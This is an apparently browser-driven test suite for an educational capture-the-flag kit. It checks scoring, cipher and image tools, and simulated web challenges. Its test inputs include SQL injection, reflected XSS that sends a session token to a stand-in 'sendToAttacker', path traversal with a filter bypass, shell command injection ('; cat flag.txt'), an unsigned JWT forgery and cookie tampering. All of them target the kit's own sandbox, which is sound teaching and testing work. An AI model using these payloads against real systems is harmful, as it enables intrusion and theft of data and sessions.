"""Plays the whole kit in a real browser, the way a student would."""
import functools
import http.server
import json
import shutil
import sys
import threading
from pathlib import Path

import pytest

pw = pytest.importorskip("playwright.sync_api")
ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tools"))
import build  # noqa: E402

TOTAL = 4950
CHROME = shutil.which("google-chrome") or shutil.which("chromium")
pytestmark = pytest.mark.skipif(CHROME is None, reason="Chrome not installed")


@pytest.fixture(scope="module")
def base():
    handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(ROOT))
    handler.log_message = lambda *a, **k: None
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{srv.server_address[1]}"
    srv.shutdown()


@pytest.fixture()
def page(base):
    with pw.sync_playwright() as p:
        b = p.chromium.launch(executable_path=CHROME, args=["--no-sandbox"])
        pg = b.new_context(viewport={"width": 1180, "height": 900}).new_page()
        pg.errors = []
        pg.on("pageerror", lambda e: pg.errors.append(str(e)))
        pg.goto(base + "/index.html")
        yield pg
        assert pg.errors == []
        b.close()


def open_ch(pg, cid):
    pg.click(f'[data-id="{cid}"]')
    pg.wait_for_selector("#flag")


def submit(pg, flag):
    pg.fill("#flag", flag)
    pg.click("#flagform button")


def has(pg, text, timeout=5000):
    pw.expect(frame(pg).locator("body")).to_contain_text(text, timeout=timeout)


def frame(pg):
    return pg.frame_locator(".simframe")


def test_every_flag_scores_and_total_adds_up(page):
    from_js = json.loads(page.evaluate("() => JSON.stringify(1)"))
    assert from_js == 1
    pts = {}
    for cid in build.FLAGS:
        open_ch(page, cid)
        submit(page, "FLAG{wrong}")
        assert "Not the flag" in page.inner_text("#fmsg")
        submit(page, build.FLAGS[cid].upper())                       # capitals do not matter
        page.wait_for_selector("#fmsg.ok")
        pts[cid] = int(page.inner_text("#fmsg").split("+")[1].split()[0])
    assert sum(pts.values()) == TOTAL
    assert page.inner_text("#score").startswith(f"{TOTAL} / {TOTAL}")
    page.reload()                                                    # progress survives a reload
    assert page.inner_text("#score").startswith(f"{TOTAL} / {TOTAL}")


def test_missing_braces_get_a_helpful_message(page):
    open_ch(page, "caesar")
    submit(page, "caesar_was_a_roman")
    assert "Include the braces" in page.inner_text("#fmsg")


def test_hints_cost_points_in_order(page):
    open_ch(page, "sqli")
    assert page.locator('#hints button[data-h="1"]').is_disabled()
    page.click('#hints button[data-h="0"]')
    page.click('#hints button[data-h="1"]')
    assert page.inner_text(".chead .y") == "190 pts"
    submit(page, build.FLAGS["sqli"])
    page.wait_for_selector("#fmsg.ok")
    assert "+190" in page.inner_text("#fmsg")
    assert page.locator("#flag").is_disabled()


def test_caesar_workbench_shows_the_answer(page):
    open_ch(page, "caesar")
    assert build.FLAGS["caesar"].lower() in page.inner_text(".wbtable").lower()


def test_vigenere_and_rail_tools_decode(page):
    open_ch(page, "vigenere")
    page.click('.tabs button[data-t="vig"]')
    page.fill("#vk", "SENTINEL")
    assert build.FLAGS["vigenere"].lower() in page.inner_text("#vo").lower()
    open_ch(page, "rail")
    page.click('.tabs button[data-t="rail"]')
    assert build.FLAGS["rail"].lower() in page.inner_text("#ro").lower()


def test_xor_tool_puts_the_right_key_first(page):
    open_ch(page, "xor")
    page.click('.tabs button[data-t="xor"]')
    first = page.locator(".wbtable tr").first
    assert first.inner_text().startswith("0x2a")
    assert build.FLAGS["xor"] in first.inner_text()


def test_substitution_tool_lets_you_solve_it(page):
    open_ch(page, "subst")
    page.click('.tabs button[data-t="freq"]')
    top = page.locator(".bar b").first.inner_text().lower()
    page.fill(f'input[data-c="{top}"]', "e")
    assert "e" in page.inner_text("#fo")


def test_image_lab_metadata_strings_lsb(page):
    open_ch(page, "meta")
    page.wait_for_selector(".ilview")
    assert build.FLAGS["meta"] in page.inner_text(".ilpane")
    open_ch(page, "eof")
    page.wait_for_selector(".ilview")
    page.click('.tabs button[data-t="strings"]')
    assert build.FLAGS["eof"] in page.inner_text(".ilpane")
    open_ch(page, "lsb")
    page.wait_for_selector(".ilview")
    page.click('.tabs button[data-t="lsb"]')
    assert build.FLAGS["lsb"] in page.inner_text("#lo")
    page.select_option("#lc", "1")                                   # wrong channel shows junk
    assert build.FLAGS["lsb"] not in page.inner_text("#lo")


def test_enhance_makes_the_hidden_text_visible(page):
    open_ch(page, "contrast")
    page.wait_for_selector(".ilview")

    def spread():
        return page.evaluate("""() => { const c = document.querySelector('.ilview'); const d = c.getContext('2d').getImageData(0,0,c.width,c.height).data;
          let lo = 255, hi = 0; for (let i = 0; i < d.length; i += 4) { lo = Math.min(lo, d[i]); hi = Math.max(hi, d[i]); } return hi - lo; }""")
    assert spread() <= 3
    page.click('.tabs button[data-t="enhance"]')
    page.click("#auto")
    assert spread() > 200


def test_web_robots_and_source(page):
    open_ch(page, "robots")
    page.fill(".simurl", "/robots.txt")
    page.click(".simbar button")
    pw.expect(frame(page).locator("body")).to_contain_text("admin-backup")
    page.fill(".simurl", "/admin-backup/")
    page.click(".simbar button")
    pw.expect(frame(page).locator("body")).to_contain_text(build.FLAGS["robots"])
    open_ch(page, "source")
    page.click('.simtabs button[data-v="source"]')
    assert build.FLAGS["source"] in page.inner_text(".simsrc")


def test_web_client_side_password(page):
    open_ch(page, "clientpw")
    page.click('.simtabs button[data-v="source"]')
    assert "expected" in page.inner_text(".simsrc")
    frame(page).locator("#pw").fill("cyber-saint-2026")
    frame(page).locator("#go").click()
    pw.expect(frame(page).locator("#msg")).to_contain_text(build.FLAGS["clientpw"])


def test_web_cookie_tampering(page):
    open_ch(page, "cookie")
    page.fill(".simurl", "/admin")
    page.click(".simbar button")
    assert "403" in page.inner_text(".simstatus")
    page.click('.simtabs button[data-v="cookies"]')
    page.fill('input[data-n="role"]', "YWRtaW4=")
    page.click(".ckSave")
    pw.expect(frame(page).locator("body")).to_contain_text(build.FLAGS["cookie"])


def test_web_idor(page):
    open_ch(page, "idor")
    frame(page).locator("a").click()
    pw.expect(frame(page).locator("body")).to_contain_text("alice")
    page.fill(".simurl", "/api/notes?id=1")
    page.click(".simbar button")
    pw.expect(frame(page).locator("body")).to_contain_text(build.FLAGS["idor"])


def test_web_sql_injection_and_errors(page):
    open_ch(page, "sqli")
    frame(page).locator('input[name="username"]').fill("admin")
    frame(page).locator('input[name="password"]').fill("guess")
    frame(page).locator("button").click()
    has(page, "Login failed")
    page.fill(".simurl", "/")
    page.click(".simbar button")
    frame(page).locator('input[name="username"]').fill("admin'")
    frame(page).locator("button").click()
    has(page, "Database error")
    has(page, "SELECT * FROM users")
    page.fill(".simurl", "/")
    page.click(".simbar button")
    frame(page).locator('input[name="username"]').fill("admin'--")
    frame(page).locator("button").click()
    has(page, build.FLAGS["sqli"])


def test_web_xss_runs_in_the_sandbox_and_reports_the_token(page):
    open_ch(page, "xss")
    page.fill(".simurl", "/search?q=<b>bold</b>")
    page.click(".simbar button")
    assert frame(page).locator("p b").inner_text() == "bold"                # not escaped
    page.fill(".simurl", "/search?q=<script>sendToAttacker('wrong')</script>")
    page.click(".simbar button")
    page.wait_for_selector(".simlog")
    assert "not the session token" in page.inner_text(".simlog")
    page.fill(".simurl", "/search?q=<script>sendToAttacker(sessionToken)</script>")
    page.click(".simbar button")
    page.wait_for_function("document.querySelector('.simlog').innerText.includes('FLAG{')")
    assert build.FLAGS["xss"] in page.inner_text(".simlog")
    assert page.evaluate("() => document.querySelector('.simframe').getAttribute('sandbox')") == "allow-scripts allow-forms"


def test_sandboxed_page_cannot_reach_the_kit(page):
    open_ch(page, "xss")
    probe = ("<script>var r='denied';try{localStorage.getItem('a');r='ls'}catch(e){}"
             "try{parent.document.title;r='parent'}catch(e){}sendToAttacker(r)</script>")
    page.fill(".simurl", "/search?q=" + probe)
    page.click(".simbar button")
    page.wait_for_selector(".simlog")
    assert "received: denied" in page.inner_text(".simlog")


def test_scoreboard_codes_and_ranking(page):
    page.fill("#name", "Deva")
    open_ch(page, "caesar")
    submit(page, build.FLAGS["caesar"])
    page.wait_for_selector("#fmsg.ok")
    page.click('.views button[data-view="board"]')
    assert "100" in page.inner_text("#mine .big")
    code = page.evaluate("() => import('/js/score.js').then(m => m.resultCode())")
    assert code.startswith("FL1.")
    other = page.evaluate("""() => import('/js/score.js').then(m => 'FL1.' + btoa(JSON.stringify({n:'Sam',s:{caesar:100,layers:100,xor:250},t:5})).replace(/=+$/,''))""")
    page.fill("#codes", code + "\n" + other + "\nnot-a-code")
    page.click("#rankbtn")
    rows = page.locator("#rank tbody tr")
    assert rows.count() == 2
    assert "Sam" in rows.nth(0).inner_text() and "450" in rows.nth(0).inner_text()
    assert "Skipped 1" in page.inner_text("#rankmsg")


def test_cheated_codes_are_capped(page):
    big = page.evaluate("""() => import('/js/score.js').then(m => m.parseResultCode('FL1.' + btoa(JSON.stringify({n:'X',s:{caesar:99999,nope:50},t:1})).replace(/=+$/,'')))""")
    assert big["points"] == 100 and big["solved"] == 1


def test_mobile_layout_has_no_sideways_scroll(base):
    with pw.sync_playwright() as p:
        b = p.chromium.launch(executable_path=CHROME, args=["--no-sandbox"])
        pg = b.new_context(viewport={"width": 390, "height": 844}).new_page()
        pg.goto(base + "/index.html#sqli")
        pg.wait_for_selector(".simframe")
        assert pg.evaluate("() => document.documentElement.scrollWidth <= window.innerWidth + 1")
        b.close()


def test_new_cipher_tools(page):
    open_ch(page, "atbash")
    page.click('.tabs button[data-t="convert"]')
    assert build.FLAGS["atbash"].lower() in page.inner_text(".wbpane").lower()
    open_ch(page, "binary")
    page.click('.tabs button[data-t="convert"]')
    assert build.FLAGS["binary"] in page.inner_text(".wbpane")
    open_ch(page, "morse")
    page.click('.tabs button[data-t="convert"]')
    assert "morse is dots and dashes" in page.inner_text(".wbpane")
    open_ch(page, "affine")
    page.click('.tabs button[data-t="affine"]')
    assert page.locator(".wbtable tr").first.inner_text().startswith("a=7, b=11")


def test_bitplane_view_shows_text(page):
    open_ch(page, "bitplane")
    page.wait_for_selector(".ilview")
    page.click('.tabs button[data-t="pixels"]')
    page.select_option("#pc", "2")
    page.select_option("#pb", "2")
    white = page.evaluate("""() => { const c = document.querySelector('.ilview'); const d = c.getContext('2d').getImageData(0,0,c.width,c.height).data;
      let n = 0; for (let i = 0; i < d.length; i += 4) if (d[i] === 255) n++; return n; }""")
    assert 500 < white < 640 * 360 * 0.2


def test_new_web_puzzles(page):
    open_ch(page, "urlparam")
    frame(page).locator("a").click()
    pw.expect(frame(page).locator("body")).to_contain_text("Admin access")
    page.fill(".simurl", "/profile?user=guest&admin=true")
    page.click(".simbar button")
    pw.expect(frame(page).locator("body")).to_contain_text(build.FLAGS["urlparam"])

    open_ch(page, "traversal")
    page.fill(".simurl", "/view?file=../secret/flag.txt")
    page.click(".simbar button")
    pw.expect(frame(page).locator("body")).to_contain_text("Filter removed")
    page.fill(".simurl", "/view?file=....//secret/flag.txt")
    page.click(".simbar button")
    pw.expect(frame(page).locator("body")).to_contain_text(build.FLAGS["traversal"])

    open_ch(page, "cmdi")                                            # type into the real form, not the address bar
    frame(page).locator('input[name="host"]').fill("127.0.0.1; cat flag.txt")
    frame(page).locator("button").click()
    pw.expect(frame(page).locator("body")).to_contain_text(build.FLAGS["cmdi"])

    open_ch(page, "jwt")
    page.click('.simtabs button[data-v="cookies"]')
    token = page.locator('input[data-n="session"]').input_value()
    assert token.count(".") == 2
    import base64
    u = lambda o: base64.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).decode().rstrip("=")
    forged = u({"alg": "none", "typ": "JWT"}) + "." + u({"user": "guest", "role": "admin"}) + "."
    page.fill('input[data-n="session"]', forged)
    page.click(".ckSave")
    page.fill(".simurl", "/admin")
    page.click(".simbar button")
    pw.expect(frame(page).locator("body")).to_contain_text(build.FLAGS["jwt"])
